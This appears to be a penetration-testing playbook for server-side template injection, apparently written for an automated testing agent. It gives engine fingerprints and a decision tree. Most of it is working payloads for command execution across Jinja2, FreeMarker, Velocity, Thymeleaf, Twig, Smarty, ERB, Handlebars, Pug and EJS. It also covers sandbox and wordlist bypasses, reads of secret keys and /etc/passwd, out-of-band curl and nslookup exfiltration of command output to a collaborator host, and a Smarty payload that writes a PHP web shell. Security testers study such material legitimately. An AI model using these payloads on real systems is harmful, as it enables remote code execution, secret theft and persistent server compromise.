---
name: ssti
category: vulnerabilities
description: "Server-side template injection: detect the engine from delimiter and arithmetic behaviour, fingerprint it, prove evaluation in the real render sink, then escalate to file read, secret disclosure or code execution through engine globals and sandbox escapes."
depends_on: []
---

# Server-Side Template Injection (SSTI)

Templates render untrusted data safely when the user input is passed as context and the
template source stays constant. SSTI happens when user input is concatenated into the
template source before compilation, so the engine parses it as code and executes it in the
engine's evaluation context, which usually carries the host language runtime. The terminal
consequence is code execution, but the first consequence is evaluation, and the two need
separate proof.

This file covers server-side evaluation only. Client-side template injection (Vue,
Angular, and client-side Mustache-style renderers) runs in the victim browser; it is owned
by `client-side-template-injection`, and the discriminator between them is one curl response
with the payload still literal in it.

## Mechanism

How attacker text becomes template code. Pick the row that matches the surface you found;
each row names the first test that confirms it.

| # | Mechanism | Concrete surface | What makes it injectable | First test |
|---|---|---|---|---|
| M1 | Render-time concatenation | profile/preference name ("welcome {name}"), report and export generators, error pages that echo input, subject lines | the value is placed into template source and compiled, not passed as template context | S1, S3 |
| M2 | Stored template body | admin email/notification template editors, CMS and headless CMS admin editors (Strapi, Directus, Payload), workflow engines with templated commands (Airflow, Jenkins, Argo) | the stored body is compiled again on every send and contains attacker-authored text | S10, S11 |
| M3 | Template or partial path selection | theme, language, template and partial selectors (`?template=user_theme`) | user input chooses which template file is loaded, and the file content is trusted | S1, S6 |
| M4 | Compile-option injection | EJS `settings[view options]`, lodash `_.template` options, Express query-string nesting, prototype pollution | attacker controls compiler options (`outputFunctionName`, `escape`, `varname`), so no template body is needed | S12 |
| M5 | Expression evaluation without a template file | Spring SpEL and JSP EL attributes, Thymeleaf preprocessing `__${...}__::.x`, Velocity, Solr VelocityResponseWriter | the engine evaluates expressions in an HTTP parameter or an attribute value | S3, S4, S6 |
| M6 | Second-order render sink | welcome email subject and body, SMS, push notification, PDF, admin dashboard, partner portal | the render happens after the response; the HTTP body never shows the result, so only the sink proves it | S10 |
| M7 | Context-object capability | sandboxed render where a context object exposes a public method that reaches file, network or deserialization primitives | the sandbox checks attribute names and callables, not capabilities; a Pydantic model with `parse_raw` is name-safe and capability-unsafe | S6b |
| M8 | Filter treated as a parser | wordlist or substring validator on the template body | engine built-ins can synthesise the blocked literal from integers instead of spelling it | S6c |
| M9 | Shared identity, many engines | display name on a platform with one identity service and many rendering services | the same stored text is compiled by whichever engine each service uses | S10 |

## When to Use

- Target has profile, preference or templating features ("welcome {name}").
- Email or SMS templating where the body or placeholders are user-editable.
- An error page renders user input back.
- Subject lines, export formats or report generation accept user text.
- Any 500 with a template engine name in the stack trace.
- Admin-editable templates, where a low-privilege account can write what a renderer later compiles.
- Password reset and invite flows where the name appears in outbound email.
- CMS or headless CMS admin template editors (Strapi, Directus, Payload).
- Workflow engines with templated commands (Airflow, Jenkins, Argo).

Not here: a client-side renderer only (`client-side-template-injection`), or an expression
language reached through a different sink than a template (`expression-language-injection`).

## Discovery Signals

Fingerprints that show a template engine is in play before you send a probe.

| Signal | What It Suggests |
|---|---|
| `X-Powered-By: Express` | EJS, Pug, Handlebars, Nunjucks (Node.js) |
| `Server: Werkzeug` or a Flask debug traceback | Jinja2 (Python) |
| `Server: Tornado` | Tornado templates (Python) |
| Spring Boot error page (`Whitelabel Error Page`) | Thymeleaf or FreeMarker (Java) |
| Symfony profiler bar or `X-Debug-Token` | Twig (PHP) |
| `X-Powered-By: PHP` plus a Smarty error in the stack | Smarty (PHP) |
| `Set-Cookie: JSESSIONID` plus `${...}` reflection | FreeMarker, Velocity, SpEL, Thymeleaf (Java) |
| Confluence or Atlassian branding | Velocity (Java) |
| Apache Solr admin UI | Velocity via VelocityResponseWriter |
| Rails exception page (`ActionView::Template::Error`) | ERB (Ruby) |
| `.ejs` file extension in an error path | EJS (Node.js) |
| `_.template` or lodash in the JS bundle | lodash template (Node.js), `Function()` compiler |

A 500 whose message names the engine is already a fingerprint. Force a syntax error and read
the traceback before spending requests on payload ladders (S9).

## Engine Matrix

Detection payload, confirmation payload and the sandbox expected for each engine. The
"detects" column is what the response must contain to attribute the engine.

| Engine | Language | Detection payload and expected output | Confirmation payload | Sandbox? |
|---|---|---|---|---|
| Jinja2 | Python | `{{7*'7'}}` gives `7777777` | `{{config.items()}}` | Optional (SandboxedEnvironment) |
| Mako | Python | `${7*7}` gives `49` | `<%import os%>${os.name}` | No |
| Tornado | Python | `{{7*7}}` gives `49` | `{%import os%}{{os.popen('id').read()}}` | No |
| Django templates | Python | `{{7*7}}` gives `49` | `{{settings.SECRET_KEY}}` only if settings are in context | No eval; SSTI needs a custom tag or django-jinja |
| Twig | PHP | `{{7*'7'}}` gives `49` (contrast Jinja `7777777`) | `{{dump(app)}}` | Yes (restricted methods) |
| Smarty | PHP | `{$smarty.version}` gives a version | `{system('id')}` (v2) | Partial in v3 (`{php}` deprecated) |
| FreeMarker | Java | `${7*7}` gives `49` | `<#assign x=1>${x}` | Partial (Execute blacklisted from 2.3.30) |
| Velocity | Java | `#set($x=7*7)${x}` gives `49` | `$x.class.forName("java.lang.Runtime")` | No |
| Thymeleaf | Java | `__${7*7}__::.x` gives an error containing `49` | `__${T(java.lang.Runtime)}__::.x` | No |
| SpEL | Java | `${7*7}` gives `49` (often on an error page) | `${T(java.lang.Character).toString(65)}` gives `A` | No |
| ERB | Ruby | `<%= 7*7 %>` gives `49` | `<%= File.open('/etc/passwd').read %>` | No |
| EJS | Node.js | `<%= 7*7 %>` gives `49` | `<%= process.env %>` | No |
| Pug | Node.js | `#{7*7}` gives `49` | `#{process.platform}` | No |
| Handlebars | Node.js | `{{this}}` gives `[object Object]` | `{{this.__proto__.constructor.name}}` gives `Object` | Yes (strict mode) |
| Nunjucks | Node.js | `{{7*7}}` gives `49` | `{{range(10)}}` gives an array | Optional |
| lodash template | Node.js | `<%= 7*7 %>` gives `49` | `<%= typeof process %>` gives `object` | No (`Function()` compiler) |

## Tests

Run in order. Every block uses these variables; replace them with the in-scope host and the
reflected parameter, and keep the control literal unchanged, because every positive below is
graded against it.

```bash
export TARGET='https://app.example.com'
export PARAM='name'
export HOST='app.example.com'
export CTRL='ssti-ctl-7f3a'
export TOKEN='<bearer token for an authenticated test account>'
export MAIL='<mailbox address from obsidra_test_account>'
```

### S1 - Is the parameter reflected at all

```bash
curl -sS -G "$TARGET" --data-urlencode "$PARAM=$CTRL" \
  -o /tmp/s1.body -w 'status=%{http_code} bytes=%{size_download}\n'
python3 - <<'PY'
import os
body = open('/tmp/s1.body','rb').read()
print('marker_count', body.count(os.environ['CTRL'].encode()))
PY
```

Zero occurrences means the value may still be rendered somewhere else: continue to S10
before calling the parameter inert.

### S2 - Delimiter polyglot

One request per syntax family. The point is to see which delimiters survive into the
response, not to get a number.

```bash
python3 - <<'PY'
import os, urllib.parse, urllib.request, urllib.error
polyglot = "${{<%[%'\"}}%\\"
url = os.environ['TARGET'] + '?' + urllib.parse.urlencode({os.environ['PARAM']: polyglot})
try:
    r = urllib.request.urlopen(url, timeout=20)
    body, status = r.read(), r.status
except urllib.error.HTTPError as e:
    body, status = e.read(), e.code
print('status', status, 'bytes', len(body))
print('reflected_verbatim', polyglot.encode() in body)
print(body[:400])
PY
```

### S3 - Arithmetic ladder and engine narrowing

The polyglot costs one request and two arithmetic probes catch most engines; engine
identification is a handful of requests after that. Send all of these before reading any
single result in depth.

```bash
python3 - <<'PY'
import os, urllib.parse, urllib.request, urllib.error
payloads = ["{{7*7}}", "${{7*7}}", "{{7*'7'}}", "{{7*7*7*7*7}}", "${7*7}",
            "#{7*7}", "<%=7*7%>", "{{=7*7}}", "{7*7}", "7*7"]
want = {"{{7*7}}": ["49"], "{{7*'7'}}": ["7777777", "49"], "${7*7}": ["49"],
        "#{7*7}": ["49"], "<%=7*7%>": ["49"], "{{=7*7}}": ["49"], "{7*7}": ["49"]}
for p in payloads:
    url = os.environ['TARGET'] + '?' + urllib.parse.urlencode({os.environ['PARAM']: p})
    try:
        r = urllib.request.urlopen(url, timeout=20)
        body, status = r.read(), r.status
    except urllib.error.HTTPError as e:
        body, status = e.read(), e.code
    text = body.decode('utf-8', 'replace')
    hit = [w for w in want.get(p, []) if w in text]
    print(f"{p:22} status={status:<4} bytes={len(body):<7} hits={hit} literal={p in text}")
PY
```

Read the result as follows: a hit with the payload absent is evaluation; a hit with the
payload still present is a reflection or the payload quoting itself. `{{7*'7'}}` separates
Jinja (`7777777`) from Twig and Django (`49`); `{{=7*7}}` working instead points at a client
framework (S3 answer belongs to `client-side-template-injection`).

### S4 - Engine fingerprint

```bash
# Jinja2 (Flask): config object and engine identity
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{config}}" | head -c 600; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{config.items()}}" | head -c 600; echo
# Jinja2 vs Twig: string multiplication differs, keep both results
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{7*'7'}}"; echo
# Django: settings are only reachable when the view puts them in context
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{settings.SECRET_KEY}}"; echo
# Twig (Symfony): app variable and dump helper
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{dump(app)}}" | head -c 600; echo
# FreeMarker and Velocity: directive syntax, escaped so the shell does not expand it
curl -sS -G "$TARGET" --data-urlencode "$PARAM=<#assign x=1>\${x}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM=#set(\$x=7*7)\${x}"; echo
# ERB and EJS share the same expression delimiters
curl -sS -G "$TARGET" --data-urlencode "$PARAM=<%= 7*7 %>"; echo
# Handlebars: object identity, then prototype name
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{this}}"; echo
# Smarty: engine version
curl -sS -G "$TARGET" --data-urlencode "$PARAM={\$smarty.version}"; echo
```

### S5 - Capability proof: read server-held data

An evaluated expression is not yet impact. Read something the endpoint never normally
returns, without touching the filesystem if a config object is reachable.

```bash
# Jinja2 / Flask configuration and secret key
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{config.SECRET_KEY}}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{config.items()}}" | head -c 1000; echo
# Django settings, when the context exposes them
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{settings.DATABASES}}"; echo
# Node.js environment (EJS, Pug, lodash)
curl -sS -G "$TARGET" --data-urlencode "$PARAM=<%= process.env %>" | head -c 1000; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM=#{process.env}"; echo
# ERB file read
curl -sS -G "$TARGET" --data-urlencode "$PARAM=<%= File.open('/etc/passwd').read %>" | head -c 300; echo
# FreeMarker include
curl -sS -G "$TARGET" --data-urlencode "$PARAM=<#include \"/etc/passwd\">" | head -c 300; echo
```

### S6 - Command execution proof per engine

Use one engine only, the one S3 and S4 attributed. The marker makes the output yours.

```bash
export MARK="ssti-$(date +%s)"
```

Jinja2 (Flask, Ansible, django-jinja), clean globals first, MRO walk second:

```bash
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{cycler.__init__.__globals__.os.popen('echo $MARK').read()}}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{lipsum.__globals__.os.popen('id').read()}}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{url_for.__globals__.os.popen('id').read()}}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{get_flashed_messages.__globals__['__builtins__'].__import__('os').popen('id').read()}}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{''.__class__.__mro__[1].__subclasses__()}}"; echo
```

The last one returns the subclass list; index it and call the Popen subclass for hosts where
the globals were removed: `{{''.__class__.__mro__[1].__subclasses__()[N]('echo $MARK', shell=True, stdout=-1).communicate()}}`.

Mako and Tornado:

```bash
curl -sS -G "$TARGET" --data-urlencode "$PARAM=<% import os; x=os.popen('echo $MARK').read() %>\${x}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM=\${os.popen('echo $MARK').read()}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM={% import os %}{{os.popen('echo $MARK').read()}}"; echo
```

FreeMarker (Java), classic then the 2.3.30 blacklist bypass:

```bash
curl -sS -G "$TARGET" --data-urlencode "$PARAM=<#assign ex=\"freemarker.template.utility.Execute\"?new()>\${ex(\"echo $MARK\")}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM=<#assign x=statics[\"java.lang.Runtime\"].getRuntime().exec(\"echo $MARK\")>\${x}"; echo
```

Velocity (Java, Confluence and older Spring), four directives:

```bash
cat > /tmp/payload.vm <<PAY
#set(\$e="e")
#set(\$str=\$e.getClass().forName("java.lang.Runtime"))
#set(\$cmd="echo $MARK")
\$str.getMethod("exec", \$cmd.getClass()).invoke(\$str.getMethod("getRuntime").invoke(null), \$cmd)
PAY
curl -sS -G "$TARGET" --data-urlencode "$PARAM@/tmp/payload.vm"; echo
```

Velocity surfaces on Atlassian products are macro bodies, page titles and space descriptions,
not only URL parameters; the same four directives go in each.

Pebble (Java, Spring ecosystem):

```bash
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{ \"freemarker.template.utility.Execute\"?new()(\"echo $MARK\") }}"; echo
```

Thymeleaf (Spring default), preprocessing in a parameter value:

```bash
curl -sS -G "$TARGET" --data-urlencode "$PARAM=__\${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec(\"echo $MARK\").getInputStream()).next()}__::.x"; echo
```

Twig (Symfony, Drupal), filter callbacks and the sort variant:

```bash
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{[\"echo $MARK\",1]|filter(\"system\")}}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{[\"echo $MARK\"]|map(\"system\")|join}}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{[\"echo $MARK\"]|reduce(\"system\")}}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{[\"echo $MARK\",0]|sort(\"system\")|join(',')}}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM={{app.request.query.get(0)}}"; echo
```

Smarty (PHP), version-gated:

```bash
curl -sS -G "$TARGET" --data-urlencode "$PARAM={system('echo $MARK')}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM={php}system('echo $MARK');{/php}"; echo
```

ERB (Rails, Sinatra):

```bash
curl -sS -G "$TARGET" --data-urlencode "$PARAM=<%= system(\"echo $MARK\") %>"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM=<%= \`echo $MARK\` %>"; echo
```

Handlebars: the constructor chain, written to a file because it is multi-line:

```bash
cat > /tmp/payload.hbs <<'PAY'
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
PAY
curl -sS -G "$TARGET" --data-urlencode "$PARAM@/tmp/payload.hbs"; echo
```

Pug and EJS:

```bash
curl -sS -G "$TARGET" --data-urlencode "$PARAM=#{process.mainModule.require('child_process').execSync('id')}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM=-var x = process.mainModule.require('child_process').execSync('id')"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM=<%= process.mainModule.require('child_process').execSync('id') %>"; echo
```

### S6b - Sandboxed engine: enumerate, do not guess payloads

`SandboxedEnvironment` blocks leading-underscore names and a fixed internals list. It does
not model capabilities, so a public context method that reaches a dangerous primitive is
enough. Enumerate the context with `is defined` batches, then walk one level at a time.

```bash
curl -sS -G "$TARGET" --data-urlencode "$PARAM=A={{7*7}} B=[{{ ''.__class__ }}]"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM=a{{ user is defined }} b{{ request is defined }} c{{ config is defined }} d{{ os is defined }}"; echo
curl -sS -G "$TARGET" --data-urlencode "$PARAM=d{{ user.roles[0].parse_file is defined }} e{{ user.roles[0].parse_raw is defined }} i{{ user.roles[0].model_dump is defined }}"; echo
```

`A=49 B=[]` is the signature: evaluation works, the sandbox is doing its name check. A model
object whose `parse_raw`/`parse_file`/`model_dump` probes are all defined is a capability
escape candidate; the corpus records a Pydantic v1 shim reaching `pickle.loads` this way
(`synack-065`). Batch probes as separate atoms because one template error aborts the whole
render.

### S6c - Wordlist filter: synthesise the blocked literal

When the body is rejected with a validation error rather than rendered, the filter is a
substring match. Engines with character generators can build the class name from integers.
FreeMarker `?lower_abc` returns a letter for a 1-based index:

```bash
curl -sS -G "$TARGET" --data-urlencode "$PARAM=\${6?lower_abc+18?lower_abc+5?lower_abc+5?lower_abc+13?lower_abc+1?lower_abc+18?lower_abc+11?lower_abc+5?lower_abc+18?lower_abc}"; echo
```

That ladder is how the corpus bypassed an email-body wordlist and rebuilt
`freemarker.template.utility.Execute` from integers (`synack-035`). Equivalent primitives:
`?upper_abc`, character codes, `T(java.lang.Character).toString(int)` in SpEL, string
concatenation in Twig. Prove the filter exists first by sending the plain payload and
reading the validator error.

### S7 - Blind: time-based

Only after S1 through S6 show no reflection. Two observables move without any output: time
(force a sleep) and response length (compare an evaluated arithmetic payload with the same
payload sent as literal text, `{{7*7}}` versus `7*7`). Calibrate with a control and repeat.

```bash
for P in \
  "{{lipsum.__globals__.os.popen('sleep 5').read()}}" \
  "{{lipsum.__globals__.os.popen('sleep 0').read()}}" \
  "{{7*7}}" ; do
  curl -sS -G "$TARGET" --data-urlencode "$PARAM=$P" -o /dev/null -w "%{time_total}s  $P\n"
done
```

Java equivalent (SpEL): `--data-urlencode 'name=${T(java.lang.Thread).sleep(5000)}'`.
A single slow response is noise; three consecutive runs with a stable delta and a control
that stays fast is a channel. Chain the channel to `blind-oracle-harness` for extraction.

### S8 - Blind: out-of-band

Mint the collaborator first, then place its URL inside the payload. `oob_create` returns the
url and token; `oob_hits` returns the callback with `remote_addr`, headers and body.

```bash
export OOB='https://<token>.<oob-host>/oob/<token>'
export OOBHOST='<token>.<oob-host>'
python3 - <<'PY'
import os, urllib.parse, urllib.request, urllib.error
oob, oobhost = os.environ['OOB'], os.environ['OOBHOST']
payloads = {
    # HTTP callback carrying the id output as a path segment
    "jinja-http": "{{lipsum.__globals__.os.popen('curl -s " + oob + "/$(id | tr ' ' '_')').read()}}",
    # DNS-only callback; works when HTTP egress is filtered
    "jinja-dns": "{{lipsum.__globals__.os.popen('nslookup $(id | tr ' ' '_')." + oobhost + "').read()}}",
    # Java resolver lookup, no command execution required
    "spel-dns": "${T(java.net.InetAddress).getByName('" + oobhost + "')}",
}
for name, p in payloads.items():
    url = os.environ['TARGET'] + '?' + urllib.parse.urlencode({os.environ['PARAM']: p})
    try:
        r = urllib.request.urlopen(url, timeout=20)
        print(name, 'status', r.status)
    except urllib.error.HTTPError as e:
        print(name, 'status', e.code)
PY
```

If `oob_create` reports `configured=false`, the deployment has no public collaborator; say so
and fall back to a time channel rather than inventing a URL.

### S9 - Error-based engine fingerprint

```bash
# three syntax-error shapes: unbalanced tag, division by zero, attribute on an undefined name
python3 - <<'PY'
import os, urllib.parse, urllib.request, urllib.error
engines = ["jinja2","django","twig","freemarker","velocity","thymeleaf","smarty","erb",
           "ejs","handlebars","nunjucks","mako","tornado","mustache","pug"]
for p in ["{{x}", "{{7/0}}", "{{x.__class__}}"]:
    url = os.environ['TARGET'] + '?' + urllib.parse.urlencode({os.environ['PARAM']: p})
    try:
        r = urllib.request.urlopen(url, timeout=20); body, status = r.read(), r.status
    except urllib.error.HTTPError as e:
        body, status = e.read(), e.code
    text = body.decode('utf-8', 'replace')
    named = [e for e in engines if e in text.lower()]
    print(p, 'status', status, 'engine_mentions', named)
    print(text[:300].replace('\n', ' '))
PY
```

A stack trace naming the engine is a confirmed fingerprint without any arithmetic. It is
also the cheapest way to pick the S6 block.

### S10 - Second-order: email, SMS, push and PDF render sinks

The HTTP response may never show the result. Set the value, trigger the delivery, read the
sink. The `obsidra_test_account` tool owns the mailbox; `email_check` reads the message.

```bash
# 1. store the payload in a name field that outbound mail renders
curl -sS -X POST "$TARGET/api/profile" -H 'Content-Type: application/json' \
  -d "{\"firstName\":\"{{7*7}}\",\"lastName\":\"$CTRL\"}" -o /tmp/s10.set -w 'set=%{http_code}\n'
# 2. trigger the send (signup, invite, password reset)
curl -sS -X POST "$TARGET/api/invite" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$MAIL\"}" -o /tmp/s10.send -w 'send=%{http_code}\n'
```

Then read the mailbox with `obsidra_test_account` and `action="email_check"`, and look for
`49` in the subject and body. Subject lines are templated too. The same pattern applies to
PDF, export and notification sinks: trigger and read the artifact, not the API response.
Partner portals and admin dashboards that render the same stored name are additional sinks.
Email-rendered SSTI is invisible in the web response; that is exactly why it survives, and two
well-known bounties (Glovo, Unikrn) were email-rendered SSTI that never touched the web page.

### S11 - Template editor sink

An admin editor that stores a template body and compiles it later is an RCE sink the moment
the editor is reachable, including from a low-privilege account that escalates to it.

```bash
curl -sS -X PUT "$TARGET/api/admin/email-templates/welcome" \
  -H 'Content-Type: application/json' -H "Authorization: Bearer $TOKEN" \
  -d "{\"subject\":\"hello\",\"body\":\"probe {{7*7}} $CTRL\"}" -o /tmp/s11.put -w 'put=%{http_code}\n'
# render the stored template: preview endpoint, sent-mail log, or trigger the real send
curl -sS "$TARGET/api/admin/email-templates/welcome/preview" \
  -H "Authorization: Bearer $TOKEN" -o /tmp/s11.render -w 'render=%{http_code}\n'
grep -o 'probe 49' /tmp/s11.render
```

A probe that looks inert in the editor may evaluate in the rendering sink, and the reverse:
test the render path. Prior payloads left in a sent-mail log are a free fingerprint and a
free finding nobody reported. Templates compiled by lodash `_.template` are the same sink:
the Strapi template editor was rated critical for exactly this path.

### S12 - Compile-option injection and prototype pollution

EJS before 3.1.7 takes `outputFunctionName` from view options and writes it into the
compiled function body (CVE-2022-29078). The same shape exists wherever a template engine
reads options from a query/body object built by a nested query-string parser.

```bash
curl -sS -G "$TARGET/view" \
  --data-urlencode 'settings[view options][outputFunctionName]=x;process.mainModule.require("child_process").execSync("id");y' \
  -o /tmp/s12.out -w 'status=%{http_code}\n'
grep -o 'uid=[0-9]*' /tmp/s12.out

# lodash/doT varname pollution when a prototype-pollution primitive exists
curl -sS -G "$TARGET/render" \
  --data-urlencode '__proto__[varname]=a;process.mainModule.require("child_process").execSync("id");b' \
  -o /tmp/s12b.out -w 'status=%{http_code}\n'
```

EJS 3.1.7 validates `outputFunctionName`; target `escape` or `localsName` instead when the
installed version is patched. Prototype pollution plus a `Function()`-compiling engine is a
chain, so route the pollution finding through `prototype-pollution` and keep this file for
the template half.

### S13 - Automation: tplmap and the in-image fallback

tplmap is not baked into the image. It is operator-installed, and its repository README names
the interpreter its branch requires; install it on the operator host, not in the container.

```bash
# Operator host only (not available inside the image):
git clone https://github.com/epinna/tplmap /opt/tplmap
python3 -m venv /opt/tplmap/.venv && /opt/tplmap/.venv/bin/pip install -r /opt/tplmap/requirements.txt
/opt/tplmap/.venv/bin/python /opt/tplmap/tplmap.py -u "$TARGET/?$PARAM=*" --os-cmd='id'
```

In-image fallback: the S3 ladder already is the detector. For exploitation, loop the S6
payloads from a file and stop on the first marker:

```bash
python3 - <<'PY'
import os, urllib.parse, urllib.request, urllib.error
mark = os.environ.get('MARK', 'ssti-marker')
payloads = [
    "{{7*7}}",
    "{{cycler.__init__.__globals__.os.popen('echo " + mark + "').read()}}",
    "${7*7}",
    "<%= 7*7 %>",
]
for p in payloads:
    url = os.environ['TARGET'] + '?' + urllib.parse.urlencode({os.environ['PARAM']: p})
    try:
        r = urllib.request.urlopen(url, timeout=20); body, status = r.read(), r.status
    except urllib.error.HTTPError as e:
        body, status = e.read(), e.code
    text = body.decode('utf-8', 'replace')
    print(status, len(body), p, 'MARKER' if mark in text or '49' in text else '')
PY
```

## Decision Tree

```text
reflected parameter
+- S1 marker missing in body
|  +- S10 second-order sink (email/PDF/push/admin log): marker or 49 there -> SSTI, read sink
|  +- S11 template editor: body stored then compiled -> probe preview/render
|  +- S9 500 with engine name -> record fingerprint, continue with that engine
|  `- nothing anywhere -> record as negative fact, stop
+- S2 reflected verbatim, no evaluation
|  +- S3 payload is echoed with delimiters intact -> stored/display only, not SSTI
|  `- S3 {{=7*7}} evaluates only in the browser DOM -> client-side-template-injection
+- S3 evaluation (49, or 7777777 for Jinja)
|  +- {{7*'7'}} = 7777777 -> Jinja2 family -> S6 Jinja block (globals first, MRO second)
|  +- {{7*'7'}} = 49        -> Twig, Django, or another string-aware engine
|  |  +- S4 {{dump(app)}} or Symfony headers -> Twig -> S6 filter callbacks
|  |  `- S4 Django settings/stack -> Django templates, no eval; pivot to django-jinja or custom tags
|  +- ${7*7} = 49           -> Java family
|  |  +- Spring Whitelabel or Thymeleaf error -> S6 Thymeleaf or SpEL
|  |  +- <#assign> evaluates -> FreeMarker -> S6 Execute or statics
|  |  `- #set() evaluates -> Velocity -> S6 four-directive chain
|  +- #{7*7} = 49           -> Pug (Node), Thymeleaf, or Ruby string interpolation
|  +- <%=7*7%> = 49         -> ERB, EJS or lodash -> S5 env/file read -> S6 node or ruby block
|  `- {{this}} = [object Object] -> Handlebars -> S6 constructor chain
+- S6 blocked or sandbox error
|  +- validation error naming the body field -> wordlist filter -> S6c synthesise the literal
|  +- expression renders empty for __class__ -> sandbox working -> S6b enumerate context with is defined
|  +- braces blocked -> {% set %} / string concat; underscore blocked -> request, lipsum, cycler
|  `- Runtime/exec blocked -> build the string from T(Character).toString(int) or engine built-ins
`- no output and no error
   +- S7 time delta stable (sleep 5 vs sleep 0, three runs) -> blind SSTI, chain blind-oracle-harness
   +- S8 collaborator hit -> blind SSTI with OOB proof, bind the hit to the finding
   `- neither -> record negative with the exact control that failed
```

## Sandbox and Filter Bypass

Sandbox escapes and validation bypasses in one place. Every row keeps the payload that
escapes it.

| Engine | Restriction | Escape method | Payload |
|---|---|---|---|
| Jinja2 | `SandboxedEnvironment` | MRO walk to the Popen subclass | `{{''.__class__.__mro__[1].__subclasses__()[N]('id',shell=True,stdout=-1).communicate()}}` |
| Jinja2 | leading `_` blocked | use public globals (`lipsum`, `cycler`, `joiner`, `url_for`) | `{{cycler.__init__.__globals__.os.popen('id').read()}}` |
| Jinja2 | globals and builtins removed | enumerate context objects, not payloads | batch `{{ name is defined }}` then walk one level (S6b) |
| Twig | sandbox restricts functions | callback through `filter`/`sort`/`map`/`reduce` | `{{['id',0]|sort('system')|join}}` |
| FreeMarker | `Execute` blacklisted from 2.3.30 | reflection through `statics` or `ObjectConstructor` | `<#assign cl=statics["java.lang.Runtime"].getRuntime().exec("id")>` |
| FreeMarker | substring was blocklisted | build the literal with `?lower_abc`/`?upper_abc` integers | `${6?lower_abc+18?lower_abc...?new()('id')}` (S6c) |
| Thymeleaf | no `new` restriction in preprocessing | `T()` type reference plus `getRuntime()` | `__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x` |
| SpEL | WAF blocks `Runtime`/`exec` | build strings from character codes | `T(java.lang.Character).toString(82)+...` gives `Runtime` |
| Handlebars | strict mode, no prototype access | `lookup` helper plus `constructor.constructor` | `{{#with (lookup this 'constructor')}}{{this ('return process')()}}{{/with}}` |
| EJS | `outputFunctionName` validated from 3.1.7 | prototype pollution on `escape`/`localsName` options | `settings[view options][escape]=x;RCE;` |
| Smarty | `{php}` deprecated in v3 | `{include}` a written PHP file, or modifier abuse | `{Smarty_Internal_Write_File::writeFile('/tmp/sh.php','<?php system($_GET[c]);?>')}` |
| Velocity | no built-in sandbox | reflection through `$class.forName()` on any object | `$e.getClass().forName("java.lang.Runtime").getMethod("exec",$cmd.getClass())` |
| Any | `{{` and `}}` blocked | block syntax or concatenation | `{%set x=lipsum.__globals__.os.popen('id').read()%}{{x}}` |
| Any | `system`/`exec` blocked in PHP | other process functions or filter callbacks | `{{['id']|map('passthru')}}` |
| Any | HTML entity encoding | template evaluates before output encoding; inject in a non-HTML context | query or path parameter, not an HTML body |
| Any | strict output filtering or CSP | blind channel, no reflected output needed | `{{lipsum.__globals__.os.popen('nslookup $(id).TOKEN.oob').read()}}` |
| Any | no HTTP reflection at all | render a sink you can read (email, PDF, log, admin panel) | S10 |

## Validation

SSTI is proved by evaluation with a control, then by a capability. In order:

1. Evaluation pair: two arithmetic sends with different operands (`{{7*7}}` and `{{7*8}}`)
   return `49` and `56`, and the literal control `7*7` is not evaluated. Record both
   request/response pairs; one number is a coincidence or the app's own arithmetic.
2. Engine attribution: two engine-specific probes agree (for example `{{7*'7'}}` gives
   `7777777` and `{{config}}` dumps a Flask config; or `<#assign>` evaluates and
   `<#include>` works). A single `49` does not name the engine.
3. Capability: read data the endpoint never returns normally (config value, env var, file
   content) and show the exact bytes. Note permissions: `/etc/passwd` readable, `/etc/shadow`
   not, is a permissions statement, not a template limitation.
4. Execution: a unique marker echoed through the engine appears in the response or in the
   sink (`echo ssti-<timestamp>`), with the command text absent from the response. `id`
   output alone is weaker than your own marker because it can be a canned sample.
5. Blind: the time channel has a control (sleep 0 stays fast, sleep 5 is slow, three runs),
   or the collaborator hit exists with `remote_addr`, user-agent and request line, bound to
   the traffic that produced it.
6. Second order: the rendered artifact (email subject/body, PDF, log) shows `49` while the
   literal control shows `7*7`. Capture the artifact, not only the trigger request.

Disconfirm before you file: the false-positive table below. A blocked RCE payload proves a
filter exists, never that the engine is safe. An empty sandbox expression proves the sandbox
works on that name, not that no capability is reachable.

## False Positives

| What it looks like | Why it mimics SSTI | Discriminator |
|---|---|---|
| Client-side rendering (Vue, Angular, client Mustache) | `{{7*7}}` becomes `49` in the browser | plain curl response contains the literal payload; no server render change (S3) |
